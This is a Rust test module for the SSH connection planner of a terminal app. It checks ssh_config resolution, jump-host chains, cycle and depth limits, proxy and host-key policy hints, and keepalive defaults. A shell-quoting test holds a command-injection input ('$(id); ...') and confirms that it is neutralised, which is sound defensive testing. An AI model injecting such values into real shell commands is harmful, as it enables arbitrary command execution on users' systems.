    fn a_host_ssh_config_does_not_name_is_used_as_written() {
        let d = with_cfg(PROD);
        let p = plan_from_bookmark(&ssh("t", "plain.example", "u"), &none, &d).expect("plan");
        assert_eq!(
            (
                p.options.target.host.as_str(),
                p.options.target.port,
                p.options.target.user.as_str()
            ),
            ("plain.example", 22, "u")
        );
        assert!(p.options.jumps.is_empty() && p.hops.len() == 1);
    }

    #[test]
    fn a_proxy_command_in_ssh_config_applies_only_when_the_bookmark_brings_no_path() {
        let d = with_cfg("Host via\n  HostName real.example\n  ProxyCommand nc %h %p\n");
        let p = plan_from_bookmark(&ssh("t", "via", "u"), &none, &d).expect("plan");
        assert!(matches!(&p.options.proxy, Some(CoreProxy::Command { .. })));
        let mut b = ssh("t", "via", "u");
        s_mut(&mut b).proxy = socks(1080, None);
        let p = plan_from_bookmark(&b, &none, &d).expect("plan");
        assert!(
            matches!(&p.options.proxy, Some(CoreProxy::Socks5 { .. })),
            "the bookmark's own proxy wins"
        );
    }

    #[test]
    fn the_destination_a_secret_is_bound_to_is_the_resolved_one() {
        let c = cfg(PROD);
        let r = resolve_alias(&c, "prod", 22, "").expect("resolve");
        assert_eq!(
            (
                r.options.target.host.as_str(),
                r.options.target.port,
                r.options.target.user.as_str()
            ),
            ("10.1.2.3", 2222, "deploy")
        );
        // Explicit fields are passed on as overrides, a default port is not.
        let r = resolve_alias(&c, "prod", 2022, "me").expect("resolve");
        assert_eq!(
            (r.options.target.port, r.options.target.user.as_str()),
            (2022, "me")
        );
        let h = config_hint_from(&c, "prod").expect("hint");
        assert_eq!(
            (h.hostname.as_str(), h.user.as_str(), h.port),
            ("10.1.2.3", "deploy", 2222)
        );
        assert!(
            h.describe("prod")
                .starts_with("from ssh_config: HostName 10.1.2.3, User deploy, Port 2222")
        );
        assert!(config_hint_from(&c, "unrelated.example").is_none());
        // A port of 22 in the bookmark is "not set": the hint must say ssh_config's port is used then.
        let text = h.describe("prod");
        assert!(
            text.contains("except its port") && text.contains("Port 2222 from ssh_config is used"),
            "{text}"
        );
        let plain = config_hint_from(&cfg("Host plain\n  User u\n"), "plain")
            .expect("hint")
            .describe("plain");
        assert!(
            plain.ends_with("What this bookmark sets itself wins."),
            "{plain}"
        );
        // A generic block does not make every host look configured.
        let generic = cfg("Host *\n  User everyone\n  ServerAliveInterval 5\n");
        assert!(config_hint_from(&generic, "plain.example").is_none());
    }

    /// The editor says which host-key policy is in force, including one that comes from a
    /// `Host *` block (audit 4, F2): accept-new and no add a new key without asking.
    #[test]
    fn the_editor_hint_names_the_effective_host_key_policy() {
        let auto = cfg("Host *\n  StrictHostKeyChecking accept-new\n");
        let h = config_hint_from(&auto, "new.example").expect("a policy alone makes a hint");
        assert_eq!(h.strict, StrictHostKeyChecking::AcceptNew);
        let text = h.describe("new.example");
        assert!(
            text.contains("StrictHostKeyChecking accept-new")
                && text.contains("added to known_hosts without asking"),
            "{text}"
        );
        let no = cfg("Host box\n  StrictHostKeyChecking no\n");
        assert!(
            config_hint_from(&no, "box")
                .expect("hint")
                .describe("box")
                .contains("StrictHostKeyChecking no (")
        );
        let yes = cfg("Host box\n  StrictHostKeyChecking yes\n");
        assert!(
            config_hint_from(&yes, "box")
                .expect("hint")
                .describe("box")
                .contains("is refused")
        );
        // The default says nothing about a policy.
        let plain = config_hint_from(&cfg("Host plain\n  User u\n"), "plain")
            .expect("hint")
            .describe("plain");
        assert!(!plain.contains("StrictHostKeyChecking"), "{plain}");
        assert_eq!(strict_policy_text(StrictHostKeyChecking::Ask), None);
    }

    #[test]
    fn shell_quote_cases() {
        assert_eq!(shell_quote("abc"), "'abc'");
        assert_eq!(shell_quote(""), "''");
        assert_eq!(shell_quote("a'b"), "'a'\\''b'");
        assert_eq!(shell_quote("$(id); `x` \"q\""), "'$(id); `x` \"q\"'");
        assert_eq!(shell_quote("''"), "''\\'''\\'''");
    }

    fn inline(id: &str, host: &str, user: &str, port: u16) -> InlineHost {
        InlineHost {
            id: id.into(),
            host: host.into(),
            port,
            username: user.into(),
            auth_order: vec![AuthMethod::Password],
            key_path: Some("/k/hop".into()),
            use_agent: false,
            extra: Default::default(),
        }
    }

    #[test]
    fn inline_jump_hosts() {
        let mut b = ssh("t", "inner", "u");
        s_mut(&mut b).jump_chain = vec![
            JumpHost::Inline(inline("h1", "bastion", "ops", 2200)),
            JumpHost::Inline(inline("h2", "mid", "ops2", 22)),
        ];
        let p = plan(&b);
        assert_eq!(p.options.jumps.len(), 2);
        let j = &p.options.jumps[0];
        assert_eq!(
            (j.host.as_str(), j.port, j.user.as_str()),
            ("bastion", 2200, "ops")
        );
        assert_eq!(j.auth, vec![CoreAuth::Password]);
        assert_eq!(j.identity_files, vec![PathBuf::from("/k/hop")]);
        assert!(j.identities_only);
        assert_eq!(p.hops.len(), 3);
        assert_eq!(p.hops[0].inline_id.as_deref(), Some("h1"));
        assert_eq!(p.hops[0].owner, b.id);
        assert_eq!(p.hops[1].inline_id.as_deref(), Some("h2"));
        assert_eq!((p.hops[1].index, p.hops[2].index), (1, 2));
        assert_eq!(p.hops[2].inline_id, None);
        s_mut(&mut b).jump_chain = vec![JumpHost::Inline(inline("h1", "ba d", "ops", 22))];
        assert!(matches!(err(&b), PlanError::InvalidHost { .. }));
    }

    fn lookup_of(list: Vec<Bookmark>) -> impl Fn(&str) -> Option<Bookmark> {
        let m: HashMap<String, Bookmark> = list.into_iter().map(|b| (b.id.clone(), b)).collect();
        move |id: &str| m.get(id).cloned()
    }

    #[test]
    fn bookmark_jump_references_are_resolved() {
        let mut bastion = ssh("Bastion", "bastion.example.com", "ops");
        s_mut(&mut bastion).port = 2200;
        s_mut(&mut bastion).key_path = Some("/k/b".into());
        let mut b = ssh("inner", "10.0.0.5", "u");
        s_mut(&mut b).jump_chain = vec![JumpHost::Bookmark {
            bookmark_id: bastion.id.clone(),
        }];
        let l = lookup_of(vec![bastion.clone()]);
        let p = plan_from_bookmark(&b, &l, &PlanDefaults::default()).expect("plan");
        assert_eq!(p.options.jumps.len(), 1);
        let j = &p.options.jumps[0];
        assert_eq!(
            (j.host.as_str(), j.port, j.user.as_str()),
            ("bastion.example.com", 2200, "ops")
        );
        assert_eq!(j.identity_files, vec![PathBuf::from("/k/b")]);
        assert_eq!(p.hops[0].bookmark_id.as_deref(), Some(bastion.id.as_str()));
        assert_eq!(p.hops[0].owner, bastion.id);
        assert_eq!(p.hops[0].label, "Bastion");
        assert_eq!(p.hops[1].owner, b.id);
    }

    #[test]
    fn referenced_bookmarks_follow_their_own_chain_first() {
        let outer = ssh("outer", "outer.example.com", "o");
        let mut mid = ssh("mid", "mid.example.com", "m");
        s_mut(&mut mid).jump_chain = vec![
            JumpHost::Inline(inline("ih", "pre", "p", 22)),
            JumpHost::Bookmark {
                bookmark_id: outer.id.clone(),
            },
        ];
        let mut b = ssh("t", "end", "u");
        s_mut(&mut b).jump_chain = vec![JumpHost::Bookmark {
            bookmark_id: mid.id.clone(),
        }];
        let l = lookup_of(vec![outer.clone(), mid.clone()]);
        let p = plan_from_bookmark(&b, &l, &PlanDefaults::default()).expect("plan");
        let hosts: Vec<&str> = p.options.jumps.iter().map(|e| e.host.as_str()).collect();
        assert_eq!(hosts, vec!["pre", "outer.example.com", "mid.example.com"]);
        assert_eq!(
            (p.hops[0].owner.as_str(), p.hops[0].inline_id.as_deref()),
            (mid.id.as_str(), Some("ih"))
        );
        assert_eq!(
            p.hops.iter().map(|h| h.index).collect::<Vec<_>>(),
            vec![0, 1, 2, 3]
        );
    }

    #[test]
    fn dangling_reference_names_both_sides() {
        let mut b = ssh("My server", "h", "u");
        s_mut(&mut b).jump_chain = vec![JumpHost::Bookmark {
            bookmark_id: "gone-id".into(),
        }];
        let e = err(&b);
        assert_eq!(
            e,
            PlanError::DanglingJump {
                from_title: "My server".into(),
                bookmark_id: "gone-id".into()
            }
        );
        let text = e.to_string();
        assert!(
            text.contains("My server")
                && text.contains("gone-id")
                && text.contains("no longer exists")
        );
        let mut mid = ssh("mid", "m", "u");
        s_mut(&mut mid).jump_chain = vec![JumpHost::Bookmark {
            bookmark_id: "zzz".into(),
        }];
        s_mut(&mut b).jump_chain = vec![JumpHost::Bookmark {
            bookmark_id: mid.id.clone(),
        }];
        let l = lookup_of(vec![mid]);
        let e = plan_from_bookmark(&b, &l, &PlanDefaults::default()).unwrap_err();
        assert_eq!(
            e,
            PlanError::DanglingJump {
                from_title: "mid".into(),
                bookmark_id: "zzz".into()
            }
        );
    }

    #[test]
    fn jump_target_must_be_ssh() {
        let local = Bookmark::new("shell", Session::Local(Default::default()));
        let mut b = ssh("t", "h", "u");
        s_mut(&mut b).jump_chain = vec![JumpHost::Bookmark {
            bookmark_id: local.id.clone(),
        }];
        let l = lookup_of(vec![local]);
        let e = plan_from_bookmark(&b, &l, &PlanDefaults::default()).unwrap_err();
        assert!(matches!(e, PlanError::JumpNotSsh { ref kind, .. } if kind == "local"));
        assert!(e.to_string().contains("not SSH"));
    }

    #[test]
    fn cycles_and_depth_are_refused() {
        let mut b = ssh("self", "h", "u");
        s_mut(&mut b).jump_chain = vec![JumpHost::Bookmark {
            bookmark_id: b.id.clone(),
        }];
        let l = lookup_of(vec![b.clone()]);
        assert!(matches!(
            plan_from_bookmark(&b, &l, &PlanDefaults::default()),
            Err(PlanError::JumpCycle { .. })
        ));
        let mut a = ssh("a", "ha", "u");
        let mut c = ssh("c", "hc", "u");
        s_mut(&mut a).jump_chain = vec![JumpHost::Bookmark {
            bookmark_id: c.id.clone(),
        }];
        s_mut(&mut c).jump_chain = vec![JumpHost::Bookmark {
            bookmark_id: a.id.clone(),
        }];
        let l = lookup_of(vec![a.clone(), c.clone()]);
        assert!(matches!(
            plan_from_bookmark(&a, &l, &PlanDefaults::default()),
            Err(PlanError::JumpCycle { .. })
        ));
        // A straight chain: n0 <- n1 <- ... ; nK has K jump bookmarks.
        let mut all: Vec<Bookmark> = Vec::new();
        let mut prev: Option<String> = None;
        for i in 0..(MAX_JUMP_DEPTH + 3) {
            let mut x = ssh(&format!("n{i}"), &format!("h{i}"), "u");
            if let Some(p) = &prev {
                s_mut(&mut x).jump_chain = vec![JumpHost::Bookmark {
                    bookmark_id: p.clone(),
                }];
            }
            prev = Some(x.id.clone());
            all.push(x);
        }
        let l = lookup_of(all.clone());
        let top = all.last().cloned().expect("top");
        assert!(matches!(
            plan_from_bookmark(&top, &l, &PlanDefaults::default()),
            Err(PlanError::JumpTooDeep { .. })
        ));
        let ok_top = all[MAX_JUMP_DEPTH].clone();
        assert_eq!(
            plan_from_bookmark(&ok_top, &l, &PlanDefaults::default())
                .expect("plan")
                .options
                .jumps
                .len(),
            MAX_JUMP_DEPTH
        );
    }

    #[test]
    fn forward_failures_text() {
        let info = |state, spec, last_error: Option<&str>| ForwardInfo {
            id: 1,
            spec,
            bound_port: 0,
            state,
            active_connections: 0,
            total_connections: 0,
            bytes_up: 0,
            bytes_down: 0,
            last_error: last_error.map(str::to_string),
        };
        let l = ForwardSpec::Local {
            bind_host: None,
            bind_port: 80,
            dest_host: "db".into(),
            dest_port: 5432,
        };
        let d = ForwardSpec::Dynamic {
            bind_host: Some("0.0.0.0".into()),
            bind_port: 1080,
        };
        let v = forward_failures(&[
            info(ForwardState::Active, l.clone(), None),
            info(ForwardState::Failed, l, Some("address in use")),
            info(ForwardState::Failed, d, None),
            info(
                ForwardState::Stopped,
                ForwardSpec::Dynamic {
                    bind_host: None,
                    bind_port: 1,
                },
                None,
            ),
        ]);
        assert_eq!(v.len(), 2);
        assert_eq!(
            v[0],
            "Port forward local localhost:80 -> db:5432 failed: address in use"
        );
        assert_eq!(v[1], "Port forward dynamic 0.0.0.0:1080 failed.");
    }

    /// Measurement, not a check: `cargo test --release -p nekoterm bench_export -- --ignored --nocapture`.
    #[test]
    #[ignore]
    fn bench_export_5000_alias_bookmarks() {
        let dir = std::env::temp_dir().join(format!("nekoterm-bench-{}", std::process::id()));
        std::fs::create_dir_all(&dir).expect("dir");
        let mut cfg = String::new();
        for i in 0..300 {
            cfg.push_str(&format!(
                "Host alias{i}\n  HostName real{i}.example.com\n  User u{i}\n  Port 2222\n"
            ));
        }
        cfg.push_str("Host *\n  ServerAliveInterval 30\n");
        let path = dir.join("config");
        std::fs::write(&path, cfg).expect("write");
        // SAFETY: this ignored test runs alone.
        unsafe { std::env::set_var("NEKOTERM_SSH_CONFIG", &path) };
        nekoterm_store::secrets::set_destination_resolver(Some(Arc::new(resolved_destination)));
        let store = nekoterm_store::Store::open_in_memory().expect("store");
        let vault = store
            .vault()
            .with_params(nekoterm_store::crypto::KdfParams::weak_for_tests());
        vault.init("pw").expect("init");
        for i in 0..5000 {
            store
                .create_bookmark(Bookmark::ssh(
                    format!("b{i}"),
                    format!("alias{}", i % 300),
                    "",
                ))
                .expect("bookmark");
        }
        let started = std::time::Instant::now();
        let opts = nekoterm_store::exchange::ExportOptions {
            secrets: Some((&vault, "pass")),
            kdf: nekoterm_store::crypto::KdfParams::weak_for_tests(),
        };
        let doc = store.export(&opts).expect("export");
        eprintln!(
            "BENCH export of {} bookmarks: {:?}",
            doc.bookmarks.len(),
            started.elapsed()
        );
        nekoterm_store::secrets::set_destination_resolver(None);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_plan_carries_the_destination_of_the_target_and_of_each_saved_hop_as_resolved_then() {
        let c1 = PlanDefaults::from_config(&SshConfig::parse(
            "Host web\n  HostName x1.example\n  User deploy\nHost gate\n  HostName g1.example\n",
            std::path::Path::new("c1"),
            std::path::Path::new("."),
        ));
        let c2 = PlanDefaults::from_config(&SshConfig::parse(
            "Host web\n  HostName x2.example\n  User deploy\nHost gate\n  HostName g2.example\n",
            std::path::Path::new("c2"),
            std::path::Path::new("."),
        ));
        let mut jump = Bookmark::ssh("gate", "gate", "");
        jump.id = "jump-id".into();
        let mut b = Bookmark::ssh("web", "web", "");
        if let Session::Ssh(s) = &mut b.session {
            s.jump_chain.push(JumpHost::Bookmark {
                bookmark_id: "jump-id".into(),
            });
        }
        let jc = jump.clone();
        let lookup = move |id: &str| (id == "jump-id").then(|| jc.clone());
        let p1 = plan_from_bookmark(&b, &lookup, &c1).expect("plan 1");
        let p2 = plan_from_bookmark(&b, &lookup, &c2).expect("plan 2");
        let d = |s: &str| nekoterm_store::Destination::new(s, 22, "deploy");
        assert_eq!(p1.target_destination(), Some(&d("x1.example")));
        assert_eq!(p2.target_destination(), Some(&d("x2.example")));
        // The hop that is a saved bookmark carries its own (the user is the local one for the alias).
        let hop = &p1.hops[0];
        assert_eq!(hop.bookmark_id.as_deref(), Some("jump-id"));
        assert_eq!(
            hop.dest
                .as_ref()
                .map(|d| d.parts().0.to_string())
                .as_deref(),
            Some("g1.example")
        );
        // What the plan says is what it connects to, and it does not change when the file does.
        assert_eq!(p1.options.target.host, "x1.example");
        assert_eq!(
            p1.target_destination().map(|d| d.parts().0.to_string()),
            Some(p1.options.target.host.clone())
        );
    }

    #[test]
    fn diamond_jump_dag_is_capped_by_max_total_hops() {
        // 5-level diamond where each level references the next twice -> 2^5 = 32 > MAX_TOTAL_HOPS.
        let mut map = std::collections::HashMap::new();
        for lvl in (0..=5).rev() {
            let mut s = SshSession {
                host: format!("h{lvl}.example"),
                username: "u".into(),
                ..Default::default()
            };
            if lvl < 5 {
                let next_id = format!("b{}", lvl + 1);
                s.jump_chain.push(JumpHost::Bookmark {
                    bookmark_id: next_id.clone(),
                });
                s.jump_chain.push(JumpHost::Bookmark {
                    bookmark_id: next_id,
                });
            }
            let mut bm = Bookmark::new(format!("b{lvl}"), Session::Ssh(s));
            bm.id = format!("b{lvl}");
            map.insert(bm.id.clone(), bm);
        }
        let lookup = |id: &str| map.get(id).cloned();
        let err = plan_from_bookmark(&map["b0"], &lookup, &PlanDefaults::default())
            .expect_err("diamond DAG exceeding MAX_TOTAL_HOPS must fail");
        assert!(matches!(err, PlanError::JumpTooDeep { .. }), "{err:?}");
    }

    #[test]
    fn inherited_first_hop_proxy_records_proxy_owner() {
        let mut jump = Bookmark::new(
            "bastion",
            Session::Ssh(SshSession {
                host: "b.example".into(),
                username: "u".into(),
                proxy: Some(StoreProxy::Socks5 {
                    host: "proxy.example".into(),
                    port: 1080,
                    username: Some("px".into()),
                }),
                ..Default::default()
            }),
        );
        jump.id = "jump-bm".into();
        let mut target = Bookmark::new(
            "app",
            Session::Ssh(SshSession {
                host: "app.example".into(),
                username: "u".into(),
                jump_chain: vec![JumpHost::Bookmark {
                    bookmark_id: "jump-bm".into(),
                }],
                ..Default::default()
            }),
        );
        target.id = "target-bm".into();
        let lookup = |id: &str| (id == "jump-bm").then(|| jump.clone());
        let p = plan_from_bookmark(&target, &lookup, &PlanDefaults::default()).expect("plan");
        assert_eq!(p.proxy_owner.as_deref(), Some("jump-bm"));
    }

    #[test]
    fn global_ssh_defaults_apply_unless_ssh_config_or_bookmark_overrides() {
        let mut settings = AppSettings::default();
        assert_eq!(ssh_connect_timeout_secs(&settings), 15);
        assert_eq!(ssh_keepalive_secs(&settings), 30);

        set_ssh_connect_timeout_secs(&mut settings, 45);
        set_ssh_keepalive_secs(&mut settings, 12);
        assert_eq!(ssh_connect_timeout_secs(&settings), 45);
        assert_eq!(ssh_keepalive_secs(&settings), 12);

        // 1. Empty ssh_config + bookmark with no overrides inherits global defaults.
        let empty_cfg = Arc::new(SshConfig::parse(
            "",
            std::path::Path::new("ssh_config"),
            std::path::Path::new("."),
        ));
        let d_empty = PlanDefaults::from_shared_with_settings(empty_cfg, Some(&settings));
        assert_eq!(d_empty.connect_timeout_secs, 45);
        assert_eq!(d_empty.keepalive_default_secs, 12);

        let b_plain = Bookmark::new(
            "plain",
            Session::Ssh(SshSession {
                host: "plain.example".into(),
                username: "u".into(),
                ..Default::default()
            }),
        );
        let p_plain = plan_from_bookmark(&b_plain, &|_| None, &d_empty).expect("plan");
        assert_eq!(p_plain.options.connect_timeout_secs, 45);
        assert_eq!(p_plain.options.keepalive_interval_secs, Some(12));

        // 2. Setting keepalive_secs = 0 disables keepalive globally when not overridden.
        set_ssh_keepalive_secs(&mut settings, 0);
        let d_off = PlanDefaults::from_shared_with_settings(
            Arc::new(SshConfig::parse(
                "",
                std::path::Path::new("ssh_config"),
                std::path::Path::new("."),
            )),
            Some(&settings),
        );
        let p_off = plan_from_bookmark(&b_plain, &|_| None, &d_off).expect("plan");
        assert_eq!(p_off.options.keepalive_interval_secs, None);

        // 3. ssh_config ServerAliveInterval / ConnectTimeout override global defaults.
        set_ssh_keepalive_secs(&mut settings, 12);
        let cfg_host = Arc::new(SshConfig::parse(
            "Host special\n  HostName s.example\n  ConnectTimeout 8\n  ServerAliveInterval 90\n",
            std::path::Path::new("ssh_config"),
            std::path::Path::new("."),
        ));
        let d_cfg = PlanDefaults::from_shared_with_settings(cfg_host, Some(&settings));
        let b_special = Bookmark::new(
            "special",
            Session::Ssh(SshSession {
                host: "special".into(),
                username: "u".into(),
                ..Default::default()
            }),
        );
        let p_special = plan_from_bookmark(&b_special, &|_| None, &d_cfg).expect("plan");
        assert_eq!(p_special.options.connect_timeout_secs, 8);
        assert_eq!(p_special.options.keepalive_interval_secs, Some(90));

        // 4. Bookmark explicit keepalive (including Some(0)) wins over both global and ssh_config.
        let b_bm_ka = Bookmark::new(
            "special-ka",
            Session::Ssh(SshSession {
                host: "special".into(),
                username: "u".into(),
                keepalive_interval_secs: Some(5),
                ..Default::default()
            }),
        );
        let p_bm_ka = plan_from_bookmark(&b_bm_ka, &|_| None, &d_cfg).expect("plan");
        assert_eq!(p_bm_ka.options.keepalive_interval_secs, Some(5));

        let b_bm_off = Bookmark::new(
            "special-off",
            Session::Ssh(SshSession {
                host: "special".into(),
                username: "u".into(),
                keepalive_interval_secs: Some(0),
                ..Default::default()
            }),
        );
        let p_bm_off = plan_from_bookmark(&b_bm_off, &|_| None, &d_cfg).expect("plan");
        assert_eq!(p_bm_off.options.keepalive_interval_secs, None);

        // 5. Out-of-range values clamp cleanly; restoring defaults removes keys.
        set_ssh_connect_timeout_secs(&mut settings, 1);
        assert_eq!(ssh_connect_timeout_secs(&settings), 5);
        set_ssh_connect_timeout_secs(&mut settings, 999);
        assert_eq!(ssh_connect_timeout_secs(&settings), 120);
        set_ssh_connect_timeout_secs(&mut settings, DEFAULT_SSH_CONNECT_TIMEOUT_SECS);
        set_ssh_keepalive_secs(&mut settings, DEFAULT_SSH_KEEPALIVE_SECS);
        assert!(!settings.extra.contains_key(SSH_CONNECT_TIMEOUT_KEY));
        assert!(!settings.extra.contains_key(SSH_KEEPALIVE_KEY));
    }

    #[test]
    fn excluded_host_block_does_not_leak_ssh_config_defaults_via_generic_alias() {
        let mut settings = AppSettings::default();
        set_ssh_connect_timeout_secs(&mut settings, 45);
        set_ssh_keepalive_secs(&mut settings, 15);

        let cfg_negated = Arc::new(SshConfig::parse(
            "Host !prod *\n  ServerAliveInterval 60\n  ConnectTimeout 5\n",
            std::path::Path::new("ssh_config"),
            std::path::Path::new("."),
        ));
        let d = PlanDefaults::from_shared_with_settings(cfg_negated, Some(&settings));

        let b_prod = Bookmark::new(
            "prod",
            Session::Ssh(SshSession {
                host: "prod".into(),
                username: "u".into(),
                ..Default::default()
            }),
        );
        let b_dev = Bookmark::new(
            "dev",
            Session::Ssh(SshSession {
                host: "dev".into(),
                username: "u".into(),
                ..Default::default()
            }),
        );

        let p_prod = plan_from_bookmark(&b_prod, &|_| None, &d).expect("prod plan");
        assert_eq!(p_prod.options.connect_timeout_secs, 45);
        assert_eq!(p_prod.options.keepalive_interval_secs, Some(15));

        let p_dev = plan_from_bookmark(&b_dev, &|_| None, &d).expect("dev plan");
        assert_eq!(p_dev.options.connect_timeout_secs, 5);
        assert_eq!(p_dev.options.keepalive_interval_secs, Some(60));
    }

    #[test]
    fn jump_bookmark_inherits_ssh_config_legacy_algorithms() {
        let d = with_cfg(
            "Host legacy-bastion\n  HostName 10.0.0.1\n  KexAlgorithms +diffie-hellman-group14-sha1\n",
        );
        let bastion = Bookmark::ssh("bastion", "legacy-bastion", "ops");
        let l = lookup_of(vec![bastion.clone()]);
        let mut target = through(None, vec![by_ref(&bastion)]);
        s_mut(&mut target).legacy_algorithms = true;

        let p = plan_from_bookmark(&target, &l, &d).expect("matching legacy algorithms");
        assert!(p.options.legacy_algorithms);

        // If the target has legacy_algorithms = false while the jump bookmark inherits true from
        // ssh_config, the mismatch must be caught rather than ignored.
        s_mut(&mut target).legacy_algorithms = false;
        let err = plan_from_bookmark(&target, &l, &d).unwrap_err();
        assert!(matches!(err, PlanError::LegacyMismatch { .. }), "{err}");
    }
}
